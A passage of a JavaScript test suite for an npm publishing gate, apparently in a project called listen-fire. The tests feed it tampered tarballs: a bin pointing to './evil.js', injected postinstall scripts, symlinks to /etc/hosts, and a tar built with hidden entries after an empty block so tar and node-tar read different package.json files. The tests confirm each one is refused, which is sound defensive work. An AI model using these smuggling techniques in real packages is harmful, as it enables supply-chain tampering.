    files.set('LICENSE', Buffer.from('the root licence\n'));
  });
  assert.deepEqual(problemsWith(licensed), []);
  assert.equal(clean.files.get('package.json').toString().includes('"publishConfig":{"access":"public"}'), true, 'the packed package.json folds publishConfig as pnpm pack does, leaving what it does not move');
  const packedWith = (edit) => ({ files }) => files.set('package.json', Buffer.from(JSON.stringify(edit(JSON.parse(files.get('package.json').toString())))));
  const refused = [
    ['a different name', packedWith((packed) => ({ ...packed, name: '@listen-fire/other' })), /package\.json field "name" is "@listen-fire\/other" in the file; the committed package\.json makes it "@listen-fire\/procy"/],
    ['a different version', packedWith((packed) => ({ ...packed, version: '2.0.0' })), /field "version" is "2\.0\.0"/],
    ['a postinstall script', packedWith((packed) => ({ ...packed, scripts: { postinstall: 'x' } })), /field "scripts" is/],
    ['a changed bin', packedWith((packed) => ({ ...packed, bin: { 'lf-procy': './evil.js' } })), /field "bin" is/],
    ['a changed main', packedWith((packed) => ({ ...packed, main: './evil.js' })), /field "main" is/],
    ['a removed field', packedWith(({ license, ...packed }) => packed), /field "license" is absent in the file/],
    ['an lf block', packedWith((packed) => ({ ...packed, lf: { component: 'dist/index.js' } })), /holds an "lf" block, which a process module has none of/],
    ['an unfolded publishConfig', ({ files, committed }) => files.set('package.json', Buffer.from(JSON.stringify(committed))), /field "main" is "index\.ts" in the file; the committed package\.json makes it "\.\/dist\/index\.js"/],
    ['a LICENSE that is not the repository root\'s', ({ files, folder }) => {
      put(path.dirname(path.dirname(folder)), 'LICENSE', 'the root licence\n');
      files.set('LICENSE', Buffer.from('another licence\n'));
    }, /package\/LICENSE differs from the committed LICENSE of the repository root: it must be byte for byte that file/],
    ['a LICENSE when the repository has none', ({ files }) => files.set('LICENSE', Buffer.from('a licence\n')), /package\/LICENSE is neither a file of modules\/procy at this commit/],
    ['an extra install entry', ({ files }) => files.set('lf-external.other.yaml', Buffer.from('x')), /package\/lf-external\.other\.yaml is neither a file of modules\/procy at this commit nor under dist\//],
    ['a script at the top', ({ files }) => files.set('setup.sh', Buffer.from('x')), /package\/setup\.sh is neither a file of modules\/procy at this commit/],
    ['a file in another folder', ({ files }) => files.set('lib/x.js', Buffer.from('x')), /package\/lib\/x\.js is neither/],
    ['a committed file with other bytes', ({ files }) => files.set('README.md', Buffer.from('changed')), /package\/README\.md differs from the committed modules\/procy\/README\.md/],
    ['an install entry with other bytes', ({ files }) => files.set('lf-external.yaml', Buffer.from('command: x\n')), /package\/lf-external\.yaml differs from the committed/],
    ['another list', ({ files }) => files.set('npm-shrinkwrap.json', Buffer.from('{}')), /npm-shrinkwrap\.json inside the file differs from the one made here/],
    ['no list', ({ files }) => files.delete('npm-shrinkwrap.json'), /holds no package\/npm-shrinkwrap\.json/],
    ['no install entry', ({ files }) => files.delete('lf-external.yaml'), /holds no package\/lf-external\.yaml, the install entry/],
    ['built output the package.json does not name', ({ files, committed, folder }) => {
      put(folder, 'package.json', JSON.stringify({ ...committed, files: ['lf-external.yaml', 'npm-shrinkwrap.json'] }));
    }, /package\/dist\/index\.js is under dist\/, which the committed package\.json does not name in "files"/],
    ['a file only the checkout\'s symbolic link names', ({ files, folder }) => {
      fs.symlinkSync('/etc/hosts', path.join(folder, 'linked'));
      files.set('linked', Buffer.from('x'));
    }, /package\/linked is neither a file of modules\/procy at this commit/],
  ];
  for (const [what, change, said] of refused) assert.match(problemsWith(judgedWorld(change)).join('\n'), said, what);
});

test('gate: what npm recorded and what the disk holds are each compared with the list: one more, one less and one different are each named', () => {
  const pinned = (version, extra = {}) => ({ version, integrity: realSri(version), mayBeAbsent: false, name: 'x', ...extra });
  const expected = new Map([['node_modules/a', pinned('1.0.0', { name: 'a' })], ['node_modules/b', pinned('1.0.0', { name: 'b' })], ['node_modules/c', pinned('1.0.0', { name: 'c' })], ['node_modules/o', pinned('1.0.0', { name: 'o', mayBeAbsent: true })]]);
  const placed = { 'node_modules/a': { version: '1.0.0', integrity: realSri('1.0.0') }, 'node_modules/c': { version: '1.0.0', integrity: realSri('z') }, 'node_modules/d': { version: '2.0.0', integrity: realSri('d') } };
  const onDisk = new Map([['node_modules/a', { name: 'a', version: '1.1.0' }], ['node_modules/c', { name: 'c', version: '1.0.0' }], ['node_modules/d', { name: 'd', version: '2.0.0' }], ['node_modules/e', { link: true }]]);
  assert.deepEqual(differences({ placed, onDisk, expected, whose: 'its list' }), [
    `one package different: npm installed c@1.0.0 with integrity ${realSri('z')} at node_modules/c, and its list pins c@1.0.0 with integrity ${realSri('1.0.0')}`,
    'one package more: npm installed d@2.0.0 at node_modules/d, which its list does not list',
    'one package less: its list pins b@1.0.0 at node_modules/b, and npm did not install it',
    'one package different: the disk holds a@1.1.0 at node_modules/a, and its list pins a@1.0.0',
    'one package more: the disk holds d@2.0.0 at node_modules/d, which its list does not list',
    'one package different: the disk holds a link at node_modules/e, which its list does not pin',
  ]);
  assert.deepEqual(differences({ placed: { 'node_modules/a': placed['node_modules/a'] }, onDisk: new Map(), expected: new Map([['node_modules/a', expected.get('node_modules/a')]]), whose: 'its list' }), ['one package less: npm\'s record holds a@1.0.0 at node_modules/a, and the disk holds no folder there']);
});

const pkg2 = (root, at, name) => put(root, `${at}/package.json`, JSON.stringify({ name, version: '1.0.0' }));
test('gate: a node_modules folder holds only pinned packages\' folders, scope folders, .bin links that point inside and npm\'s record; a stray file, a dot folder and a loose .bin entry are each named', () => {
  const root = scratch();
  const pkg = (at, name) => put(root, `${at}/package.json`, JSON.stringify({ name, version: '1.0.0' }));
  put(root, 'node_modules/.package-lock.json', '{}');
  pkg('node_modules/a', 'a');
  pkg('node_modules/@s/b', '@s/b');
  pkg('node_modules/a/node_modules/c', 'c');
  fs.mkdirSync(path.join(root, 'node_modules/.bin'));
  fs.symlinkSync('../a/index.js', path.join(root, 'node_modules/.bin/a'));
  assert.deepEqual([...packagesOnDisk(root).keys()].sort(), ['node_modules/@s/b', 'node_modules/a', 'node_modules/a/node_modules/c'], 'a clean tree has only packages');
  put(root, 'node_modules/lodash.js', 'module.exports = 1;\n');
  put(root, 'node_modules/.x/index.js', '');
  put(root, 'node_modules/a/node_modules/.package-lock.json', '{}');
  put(root, 'node_modules/@s/loose.txt', '');
  fs.symlinkSync('/etc/hosts', path.join(root, 'node_modules/.bin/out'));
  put(root, 'node_modules/.bin/plain', '');
  const found = packagesOnDisk(root);
  const strays = [...found].filter(([, value]) => value.stray !== undefined).map(([place, value]) => `${place}: ${value.stray}`).sort();
  assert.deepEqual(strays, [
    'node_modules/.bin/out: a .bin entry that is not a link pointing inside node_modules',
    'node_modules/.bin/plain: a .bin entry that is not a link pointing inside node_modules',
    'node_modules/.x: a folder whose name starts with a dot',
    'node_modules/@s/loose.txt: a file',
    'node_modules/a/node_modules/.package-lock.json: a file whose name starts with a dot',
    'node_modules/lodash.js: a file',
  ]);
  const problems = differences({ placed: {}, onDisk: found, expected: new Map(), whose: 'its list' }).filter((problem) => /^one entry more/.test(problem));
  assert.equal(problems.length, 6);

  // As listen-fire's compare_disk at f63fae2122: a .bin link that lands on node_modules itself, a node_modules folder deeper inside a package (Node
  // looks in lib/node_modules from lib/), and a link inside a package's own folders.
  const deeper = scratch();
  pkg2(deeper, 'node_modules/a', 'a');
  pkg2(deeper, 'node_modules/a/lib/node_modules/b', 'b');
  fs.mkdirSync(path.join(deeper, 'node_modules/.bin'));
  fs.symlinkSync('..', path.join(deeper, 'node_modules/.bin/top'));
  fs.symlinkSync('/etc/hosts', path.join(deeper, 'node_modules/a/hosts'));
  const atDeeper = packagesOnDisk(deeper);
  assert.deepEqual(atDeeper.get('node_modules/a/lib/node_modules/b'), { name: 'b', version: '1.0.0' });
  assert.deepEqual(atDeeper.get('node_modules/.bin/top'), { stray: 'a .bin entry that is not a link pointing inside node_modules' });
  assert.deepEqual(atDeeper.get('node_modules/a/hosts'), { stray: "a link inside a package's folder" });
  assert.deepEqual(differences({ placed: {}, onDisk: atDeeper, expected: new Map([['node_modules/a', { version: '1.0.0', integrity: realSri('a'), mayBeAbsent: false, name: 'a' }]]), whose: 'its list' }).filter((problem) => /lib\/node_modules\/b/.test(problem)), ['one package more: the disk holds b@1.0.0 at node_modules/a/lib/node_modules/b, which its list does not list']);
  assert.match(problems.find((problem) => /lodash\.js/.test(problem)), /^one entry more: the disk holds a file at node_modules\/lodash\.js, which its list does not account for/);
});

test('gate: the package.json and npm-shrinkwrap.json npm placed in the module\'s folder are held to the bytes the gate read from the packed file; a difference is named by file', () => {
  const root = scratch();
  put(root, 'node_modules/@s/mod/package.json', '{"name":"@s/mod"}\n');
  put(root, 'node_modules/@s/mod/npm-shrinkwrap.json', '{}\n');
  const read = { 'package.json': Buffer.from('{"name":"@s/mod"}\n'), 'npm-shrinkwrap.json': Buffer.from('{}\n') };
  assert.deepEqual(placedFilesDiffer({ folder: root, name: '@s/mod', read }), []);
  put(root, 'node_modules/@s/mod/package.json', '{"name":"@s/mod","scripts":{}}\n');
  fs.rmSync(path.join(root, 'node_modules/@s/mod/npm-shrinkwrap.json'));
  const differ = placedFilesDiffer({ folder: root, name: '@s/mod', read });
  assert.equal(differ.length, 2);
  assert.match(differ[0], /^one file different: the package\.json npm placed in node_modules\/@s\/mod \(\d+ bytes, sha256 [0-9a-f]{64}\) is not byte for byte the package\.json the gate read out of the packed file \(18 bytes, sha256 [0-9a-f]{64}\)$/);
  assert.match(differ[1], /^one file different: npm placed no npm-shrinkwrap\.json in node_modules\/@s\/mod, and the gate read one out of the packed file$/);
});

// A tar file by hand, so a test can make the two readers of it disagree: `entries` are read by every tar reader; after a single empty block
// (which `tar -x` stops at, and node-tar, inside npm, steps over) the `hidden` entries follow.
function gapTarball(entries, hidden) {
  const entry = ([name, text]) => rawTarball([{ name: `package/${name}`, body: text }], { end: Buffer.alloc(0), gzip: false });
  const empty = Buffer.alloc(512);
  const file = path.join(fs.realpathSync(scratch()), 'gap.tgz');
  fs.writeFileSync(file, zlib.gzipSync(Buffer.concat([...Object.entries(entries).map(entry), empty, ...Object.entries(hidden).map(entry), empty, empty])));
  return file;
}

test('gate: a packed file whose package.json npm unpacks differs from the one the gate read, and a file in a node_modules folder no list accounts for, each fail by name', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of FIXTURE_PACKAGES) registry.add(manifest, manifest.name === 'tidy' ? { 'node_modules/lodash.js': 'module.exports = 1;\n' } : {});
    const root = npmListRoot(WITH_PEER, {});
    const made = await makeList(root, registry.url);
    assert.equal(made.status, 0, made.stdout + made.stderr);
    const list = JSON.parse(fs.readFileSync(path.join(root, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    const { devDependencies: _dev, ...published } = WITH_PEER;
    const stray = await compareTarball(root, registry.pack(published, { 'npm-shrinkwrap.json': JSON.stringify(list) }), registry.url);
    assert.equal(stray.status, 1, stray.stdout + stray.stderr);
    assert.match(stray.stderr, /one entry more: the disk holds a file at node_modules\/tidy\/node_modules\/lodash\.js, which @listen-fire\/mod@1\.0\.0's npm-shrinkwrap\.json does not account for/);

    const clean = await loopbackRegistry();
    try {
      for (const manifest of FIXTURE_PACKAGES) clean.add(manifest);
      const cleanRoot = npmListRoot(WITH_PEER, {});
      assert.equal((await makeList(cleanRoot, clean.url)).status, 0);
      const cleanList = JSON.parse(fs.readFileSync(path.join(cleanRoot, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
      const entries = { 'package.json': JSON.stringify(published), 'npm-shrinkwrap.json': JSON.stringify(cleanList), 'index.js': 'module.exports = 1;\n', 'lf-external.yaml': MOD_ENTRY };
      const plain = await compareTarball(cleanRoot, gapTarball(entries, {}), clean.url);
      assert.equal(plain.status, 0, `${plain.stdout}${plain.stderr}: the hand made file with nothing hidden passes`);
      const hidden = await compareTarball(cleanRoot, gapTarball(entries, { 'package.json': JSON.stringify({ ...published, description: 'the one npm unpacks' }) }), clean.url);
      assert.equal(hidden.status, 1, hidden.stdout + hidden.stderr);
      // The reader now refuses the file before npm unpacks it.
      assert.match(hidden.stderr, /holds a lone zero block followed by more of the archive/);
    } finally {
      await clean.close();
    }
  } finally {
    await registry.close();
  }
});

test('gate: a placed package whose own package.json declares an install script, or that holds a binding.gyp, that the shrinkwrap does not flag is refused naming listen-fire\'s refusal; a package npm did not place is left to the modules list\'s check', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of FIXTURE_PACKAGES) registry.add(manifest.name === 'leaf' && manifest.version === '1.0.0' ? { ...manifest, scripts: { postinstall: 'node -e 0' } } : manifest, manifest.name === 'tidy' ? { 'binding.gyp': '{"targets":[]}\n' } : {});
    const root = npmListRoot(WITH_PEER, {});
    const made = await makeList(root, registry.url);
    assert.equal(made.status, 0, made.stdout + made.stderr);
    const list = JSON.parse(fs.readFileSync(path.join(root, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    const { devDependencies: _dev, ...published } = WITH_PEER;
    const flagged = structuredClone(list);
    for (const at of ['node_modules/leaf', 'node_modules/tidy']) flagged.packages[at].hasInstallScript = true;
    const honest = await compareTarball(root, registry.pack(published, { 'npm-shrinkwrap.json': JSON.stringify(flagged) }), registry.url);
    assert.equal(honest.status, 0, honest.stdout + honest.stderr);
    for (const at of ['node_modules/leaf', 'node_modules/tidy']) delete list.packages[at].hasInstallScript;
    const ran = await compareTarball(root, registry.pack({ ...published, version: '1.0.1' }, { 'npm-shrinkwrap.json': JSON.stringify({ ...list, version: '1.0.1', packages: { ...list.packages, '': { ...list.packages[''], version: '1.0.1' } } }) }), registry.url);
    assert.equal(ran.status, 1, ran.stdout + ran.stderr);
    assert.match(ran.stderr, /leaf@1\.0\.0 at node_modules\/leaf declares an install script \(its package\.json names postinstall\), and @listen-fire\/mod@1\.0\.1's npm-shrinkwrap\.json does not flag it \(hasInstallScript\), so the modules list entry's install script list would leave it out \(listen-fire refuses it as NODE_MODULE_LISTING_DIFFERS\)/);
    assert.match(ran.stderr, /tidy@1\.0\.0 at node_modules\/tidy declares an install script \(it holds a binding\.gyp, which npm builds with node-gyp\), and .* does not flag it \(hasInstallScript\).*NODE_MODULE_LISTING_DIFFERS/);
  } finally {
    await registry.close();
  }
});

test('the list made by npm for a person to look at: from the package.json without development packages, with the audit overrides as npm overrides, peers included; it is checked and written, and a forbidden version is refused', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of FIXTURE_PACKAGES) registry.add(manifest);
    const root = npmListRoot(WITH_PEER);
    const made = await makeList(root, registry.url);
    assert.equal(made.status, 0, made.stdout + made.stderr);
    assert.match(made.stdout, new RegExp(`wrote modules/mod/npm-shrinkwrap\\.json: 5 packages of @listen-fire/mod 1\\.0\\.0 \\(2 of them peers\\), each with a sha512 checksum .*checked against 1 audit overrides, made by npm itself, against ${registry.url.replace(/[./]/g, '\\$&')}`));
    const list = JSON.parse(fs.readFileSync(path.join(root, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    assert.deepEqual(Object.keys(list.packages).sort(), ['', 'node_modules/dep-a', 'node_modules/leaf', 'node_modules/opt-o', 'node_modules/peer-p', 'node_modules/tidy']);
    assert.equal(list.packages['node_modules/leaf'].version, '1.0.5', 'npm honoured the audit override over dep-a\'s exact 1.0.0');
    assert.equal(list.packages['node_modules/peer-p'].peer, true, 'the peer is in the list, as npm installs it');
    assert.equal(list.packages['node_modules/tidy'].peer, true);
    assert.equal(list.packages['node_modules/opt-o'].optional, true);
    assert.equal(list.packages[''].devDependencies, undefined, 'no development package');
    // With no override npm keeps the forbidden version, and the check of the list refuses it by name.
    const forbidden = npmListRoot(WITH_PEER, { leaf: '^1.0.5' });
    fs.writeFileSync(path.join(forbidden, 'audit-overrides.json'), JSON.stringify({ takenFrom: 'a commit', overrides: { 'dep-a>leaf': '1.0.0', 'leaf@<1.0.0': '^1.0.5' } }));
    const kept = await makeList(forbidden, registry.url);
    assert.equal(kept.status, 0, `${kept.stdout}${kept.stderr}: an override that keeps 1.0.0 is no fault of the list`);
    const direct = npmListRoot({ ...WITH_PEER, dependencies: { ...WITH_PEER.dependencies, leaf: '1.0.0' } });
    const refused = await makeList(direct, registry.url);
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.match(refused.stdout, /the audit override "leaf@<1\.0\.5" names a package @listen-fire\/mod depends on itself, so it is not given to npm/);
    assert.match(refused.stderr, /leaf 1\.0\.0 is installed, and the audit override "leaf@<1\.0\.5": "\^1\.0\.5" names it; the list holds it/);
    assert.ok(!fs.existsSync(path.join(direct, 'modules/mod/npm-shrinkwrap.json')), 'a list that is not fit is not written');
  } finally {
    await registry.close();
  }
});

test('the list made by npm (--npm, for a person to look at): any registry but the npm registry is refused in GitHub Actions, before npm runs', () => {
  const root = npmListRoot(WITH_PEER);
  const ran = spawnSync(process.execPath, [path.join(root, 'scripts/make-shrinkwrap.mjs'), path.join(root, 'modules/mod'), '--npm', '--registry', 'http://127.0.0.1:9/'], { cwd: root, encoding: 'utf8', env: { ...process.env, GITHUB_ACTIONS: 'true' } });
  assert.equal(ran.status, 1);
  assert.match(ran.stderr, /Expected the npm registry, https:\/\/registry\.npmjs\.org\/, in GitHub Actions, where a release runs; found --registry http:\/\/127\.0\.0\.1:9\//);
  const compare = spawnSync(process.execPath, [path.join(root, 'scripts/install-matches-shrinkwrap.mjs'), path.join(root, 'none.tgz'), '--registry', 'http://127.0.0.1:9/'], { cwd: root, encoding: 'utf8', env: { ...process.env, GITHUB_ACTIONS: 'true' } });
  assert.equal(compare.status, 1);
  assert.match(compare.stderr, /Expected the npm registry, https:\/\/registry\.npmjs\.org\/, in GitHub Actions, where a release is proved/);
});

test('gate: the install listen-fire does places the list npm made exactly, the peer once at the version the list pins; a different checksum, a package more, and a version an override chose outside a range are each refused', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of FIXTURE_PACKAGES) registry.add(manifest);
    const root = npmListRoot(WITH_PEER, {});
    const made = await makeList(root, registry.url);
    assert.equal(made.status, 0, made.stdout + made.stderr);
    const list = JSON.parse(fs.readFileSync(path.join(root, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    // A newer peer after the list was made: an install by range would take it.
    registry.add({ name: 'peer-p', version: '1.1.0', dependencies: { tidy: '^1.0.0' } });
    const { devDependencies: _dev, ...published } = WITH_PEER;
    const tarballOf = (shrinkwrap) => registry.pack(published, { 'npm-shrinkwrap.json': JSON.stringify(shrinkwrap) });

    const passed = await compareTarball(root, tarballOf(list), registry.url);
    assert.equal(passed.status, 0, passed.stdout + passed.stderr);
    assert.match(passed.stdout, /npm ci --ignore-scripts --omit=dev --no-audit --no-fund --install-strategy=hoisted --legacy-peer-deps=false --prefix \S+ --workspaces=false/);
    assert.match(passed.stdout, /@listen-fire\/mod@1\.0\.0: the install listen-fire add does placed exactly the 5 packages its npm-shrinkwrap\.json lists and the package itself \(same places, versions and checksums, in npm's record and on the disk\), its own package\.json and npm-shrinkwrap\.json byte for byte as the gate read them from the file, and nothing else/);
    assert.match(passed.stdout, /a bare npm install of @listen-fire\/mod@1\.0\.0 \(npm without listen-fire: .*\) puts 2 packages beside the package that the list does not hold, at the versions npm picked today: peer-p@1\.1\.0, tidy@1\.0\.0; this fails nothing/);

    const different = structuredClone(list);
    different.packages['node_modules/leaf'].integrity = realSri('another file');
    const differentRan = await compareTarball(root, tarballOf(different), registry.url);
    assert.equal(differentRan.status, 1, differentRan.stdout + differentRan.stderr);
    assert.match(differentRan.stdout + differentRan.stderr, /EINTEGRITY|one package different: npm installed leaf/);

    const more = structuredClone(list);
    more.packages['node_modules/extra-leaf'] = { ...list.packages['node_modules/leaf'] };
    const moreRan = await compareTarball(root, tarballOf(more), registry.url);
    assert.equal(moreRan.status, 1, moreRan.stdout + moreRan.stderr);
    assert.match(moreRan.stderr, /extra-leaf/);

    // The staging folder's package.json carries no overrides, so npm ci holds each listed package to the range that asks for it: a list
    // npm made under an override that moves leaf outside dep-a's exact 1.0.0 is refused by the install listen-fire does.
    const overridden = npmListRoot(WITH_PEER);
    assert.equal((await makeList(overridden, registry.url)).status, 0);
    const outside = JSON.parse(fs.readFileSync(path.join(overridden, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    assert.equal(outside.packages['node_modules/leaf'].version, '1.0.5');
    const outsideRan = await compareTarball(overridden, tarballOf(outside), registry.url);
    assert.equal(outsideRan.status, 1, outsideRan.stdout + outsideRan.stderr);
    assert.match(outsideRan.stderr, /Missing: leaf@1\.0\.0 from lock file/);
    // The cause, in one sentence: who asks for which version, what the list holds, that listen-fire add would refuse it, and the remedy.
    assert.match(outsideRan.stderr, /dep-a@1\.0\.0 asks for leaf 1\.0\.0, and the list holds leaf 1\.0\.5, which is outside that range; the staging folder this install writes carries no overrides\./);
    assert.match(outsideRan.stderr, /Expected npm to install @listen-fire\/mod@1\.0\.0 from its list the way listen-fire does; npm refused/);
  } finally {
    await registry.close();
  }
});


// ---- publish-module.sh: no route stages a package the gate has not passed ----

// A written repository holding publish-module.sh and the gate, with the process module at modules/mod. `npm stage` is a stub that writes its
// command line to stage-record and exits 0; every other npm command is the real npm, so the gate runs for real against the loopback registry.
function publishRoot(manifest) {
  const root = npmListRoot(manifest, {});
  for (const file of ['publish-module.sh', 'program.sh', 'read-module.mjs', 'sha256.mjs']) put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
  put(root, 'programs.json', JSON.stringify({ newest: '0.0.0' }));
  put(root, 'modules/mod/lf-external.yaml', 'name: mod\n');
  const realNpm = execFileSync('which', ['npm'], { encoding: 'utf8' }).trim();
  put(root, 'bin/npm', `#!/bin/sh\ncase "$1" in\n  --version) echo 11.21.3 ;;\n  stage) echo "$*" >> "${root}/stage-record" ;;\n  *) exec "${realNpm}" "$@" ;;\nesac\n`);
  put(root, 'bin/listen-fire', '#!/bin/sh\nexit 1\n');
  put(root, 'scripts/tag-on-default-branch.sh', '#!/bin/sh\nexit 0\n');
  // Stands in for check-module.sh: puts the tarball a test names where the real one puts what it packed, and writes its record.
  put(root, 'scripts/check-module.sh', `#!/bin/sh\nset -e\nmkdir -p "${root}/.checked"\ncp "$TEST_TARBALL" "${root}/.checked/mod.tgz"\necho "$(node "${root}/scripts/sha256.mjs" "${root}/.checked/mod.tgz") .checked/mod.tgz" > "${root}/.checked/mod.sha256"\n`);
  for (const file of ['bin/npm', 'bin/listen-fire', 'scripts/check-module.sh', 'scripts/publish-module.sh', 'scripts/tag-on-default-branch.sh']) fs.chmodSync(path.join(root, file), 0o755);
  return root;
}
function publish(root, { flags = [], tarball, registry, env = {} }) {
  fs.mkdirSync(path.join(root, '.checked'), { recursive: true });
  fs.copyFileSync(tarball, path.join(root, '.checked/mod.tgz'));
  fs.writeFileSync(path.join(root, '.checked/mod.sha256'), `${execFileSync(process.execPath, [path.join(root, 'scripts/sha256.mjs'), tarball], { encoding: 'utf8' }).trim()} .checked/mod.tgz\n`);
  fs.rmSync(path.join(root, 'stage-record'), { force: true });
  loopbackOnly(registry);
  return runAsync('bash', [path.join(root, 'scripts/publish-module.sh'), ...flags, 'modules/mod'], {
    cwd: root,
    env: { ...process.env, GITHUB_ACTIONS: '', GITHUB_REF_NAME: 'mod-v1.0.0', LF_PROGRAMS: path.join(root, 'bin/listen-fire'), LF_NPM_REGISTRY: registry, LF_OFFLINE_PROOF: '', TEST_TARBALL: tarball, PATH: `${path.join(root, 'bin')}:${process.env.PATH}`, ...env },
  });
}

test('publish-module.sh: a list that fails the gate stages nothing, with or without --checked; a list that passes is staged; under LF_OFFLINE_PROOF=1 it refuses to stage', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
    for (const manifest of FIXTURE_PACKAGES) registry.add(manifest);
    const made = npmListRoot(WITH_PEER, {});
    assert.equal((await makeList(made, registry.url)).status, 0);
    const list = JSON.parse(fs.readFileSync(path.join(made, 'modules/mod/npm-shrinkwrap.json'), 'utf8'));
    const { devDependencies: _dev, ...published } = WITH_PEER;
    const good = registry.pack(published, { 'npm-shrinkwrap.json': JSON.stringify(list) });
    const different = structuredClone(list);
    different.packages['node_modules/leaf'].integrity = realSri('another file');
    const bad = registry.pack(published, { 'npm-shrinkwrap.json': JSON.stringify(different) });
    const root = publishRoot(WITH_PEER);
    const staged = () => fs.existsSync(path.join(root, 'stage-record'));

    for (const flags of [[], ['--checked']]) {
      const refused = await publish(root, { flags, tarball: bad, registry: registry.url });
      assert.notEqual(refused.status, 0, `${flags}: ${refused.stdout}${refused.stderr}`);
      assert.match(refused.stdout + refused.stderr, /EINTEGRITY|one package different: npm installed leaf/);
      assert.ok(!staged(), `${flags}: npm stage was reached with a list that fails the gate`);

      const passed = await publish(root, { flags, tarball: good, registry: registry.url });
      assert.equal(passed.status, 0, `${flags}: ${passed.stdout}${passed.stderr}`);
      assert.match(passed.stdout, /the install listen-fire add does placed exactly/);
      assert.ok(staged(), `${flags}: the passing list was not staged`);
      assert.match(fs.readFileSync(path.join(root, 'stage-record'), 'utf8'), /^stage publish \S+\/\.checked\/mod\.tgz /);
    }

    // The gate also runs under --npm-only, the third way to reach the stage.
    const npmOnly = await publish(root, { flags: ['--npm-only', '--checked'], tarball: bad, registry: registry.url });
    assert.notEqual(npmOnly.status, 0, npmOnly.stdout + npmOnly.stderr);
    assert.ok(!staged(), '--npm-only staged a list that fails the gate');

    for (const flags of [[], ['--checked']]) {
      const offline = await publish(root, { flags, tarball: good, registry: registry.url, env: { LF_OFFLINE_PROOF: '1' } });
      assert.notEqual(offline.status, 0, offline.stdout + offline.stderr);
      assert.match(offline.stderr, /Expected LF_OFFLINE_PROOF to be unset when a package is staged on npm; found "1", which marks a run that is an offline proof, not a release/);
      assert.ok(!staged(), `${flags}: LF_OFFLINE_PROOF=1 staged`);
    }
    // The offline proof itself never reaches the stage: LF_SKIP_NPM ends the run before it.
    const proof = await publish(root, { flags: ['--checked'], tarball: bad, registry: registry.url, env: { LF_OFFLINE_PROOF: '1', LF_SKIP_NPM: '1' } });
    assert.equal(proof.status, 0, proof.stdout + proof.stderr);
    assert.ok(!staged());
  } finally {
    await registry.close();
  }
});

// A written repository as the verify job's fresh checkout holds it: the scripts, the committed lock and module, and no node_modules anywhere.
// The install entry the verify job's fixture commits: one a start of the module accepts.
const VERIFY_ENTRY = 'name: procy\nkind: core\nslot: models\ncommand: [node, node_modules/@listen-fire/procy/dist/index.js]\n';
function verifyRoot({ registryUrl, integrity }) {
  const root = fs.realpathSync(scratch());
  for (const file of fs.readdirSync(here).filter((name) => /\.(mjs|sh)$/.test(name) && !/^move-module/.test(name))) {
    put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
    fs.chmodSync(path.join(root, 'scripts', file), 0o755);
  }
  put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides: {} }));
  const manifest = { name: '@listen-fire/procy', version: '1.0.0', license: 'Apache-2.0', main: 'dist/index.js', types: 'dist/index.d.ts', engines: { node: '>=24' }, lfNode: { reaches: ['api.procy.example'] }, dependencies: { leaf: '^1.0.0' }, files: ['dist', 'lf-external.yaml', 'npm-shrinkwrap.json'] };
  put(root, 'modules/procy/package.json', `${JSON.stringify(manifest, null, 2)}\n`);
  put(root, 'modules/procy/lf-external.yaml', VERIFY_ENTRY);
  put(root, 'pnpm-lock.yaml', `lockfileVersion: '9.0'\n\nimporters:\n\n  modules/procy:\n    dependencies:\n      leaf:\n        specifier: ^1.0.0\n        version: 1.0.5\n\npackages:\n\n  leaf@1.0.5:\n    resolution: {integrity: ${integrity}}\n\nsnapshots:\n\n  leaf@1.0.5: {}\n`);
  // The list as the test job makes it, from the same lock, for the file it packs.
  const made = spawnSync(process.execPath, [path.join(root, 'scripts/make-shrinkwrap.mjs'), path.join(root, 'modules/procy'), '--lock', path.join(root, 'pnpm-lock.yaml'), '--registry', registryUrl], { cwd: root, encoding: 'utf8' });
  assert.equal(made.status, 0, made.stdout + made.stderr);
  const list = fs.readFileSync(path.join(root, 'modules/procy/npm-shrinkwrap.json'), 'utf8');
  fs.rmSync(path.join(root, 'modules/procy/npm-shrinkwrap.json'));
  const pack = ({ packed = manifest, shrinkwrap = list, entry = VERIFY_ENTRY, link = false, extra = {}, without = [] } = {}) => {
    const dir = fs.mkdtempSync(path.join(root, 'pack-'));
    put(dir, 'package/package.json', JSON.stringify(packed));
    put(dir, 'package/npm-shrinkwrap.json', shrinkwrap);
    put(dir, 'package/lf-external.yaml', entry);
    put(dir, 'package/dist/index.js', 'module.exports = 1;\n');
    if (!without.includes('dist/index.d.ts')) put(dir, 'package/dist/index.d.ts', 'export {};\n');
    for (const [file, content] of Object.entries(extra)) put(dir, `package/${file}`, content);
    if (link) fs.symlinkSync('..', path.join(dir, 'package/escape'));
    const file = path.join(dir, 'procy.tgz');
    // The form npm and pnpm pack write: the reader refuses any other header (bsdtar's, for one).
    fs.writeFileSync(file, rawTarball(entriesOfFolder(dir, 'package')));
    return file;
  };
  return { root, manifest, list, pack };
}
const runVerify = (root, tarball, registryUrl, env = {}) =>
  loopbackOnly(registryUrl) ??
  runAsync('bash', [path.join(root, 'scripts/verify-module.sh'), 'modules/procy', tarball, '--sha512-to', path.join(root, 'output')], {
    cwd: root,
    env: { ...process.env, GITHUB_ACTIONS: '', LF_OFFLINE_PROOF: '', LF_NPM_REGISTRY: registryUrl, HTTP_PROXY: 'http://127.0.0.1:9/', HTTPS_PROXY: 'http://127.0.0.1:9/', NO_PROXY: '127.0.0.1', ...env },
  });

test('verify-module.sh, run as the verify job runs it in a checkout with no node_modules: the list made from the committed lock must be the file\'s byte for byte, its install entries and lfNode the committed ones, and the install check must pass; then the file is kept with its sha256 and its sha512 handed on', { skip: NO_NPM }, async () => {
  const registry = await loopbackRegistry();
  try {
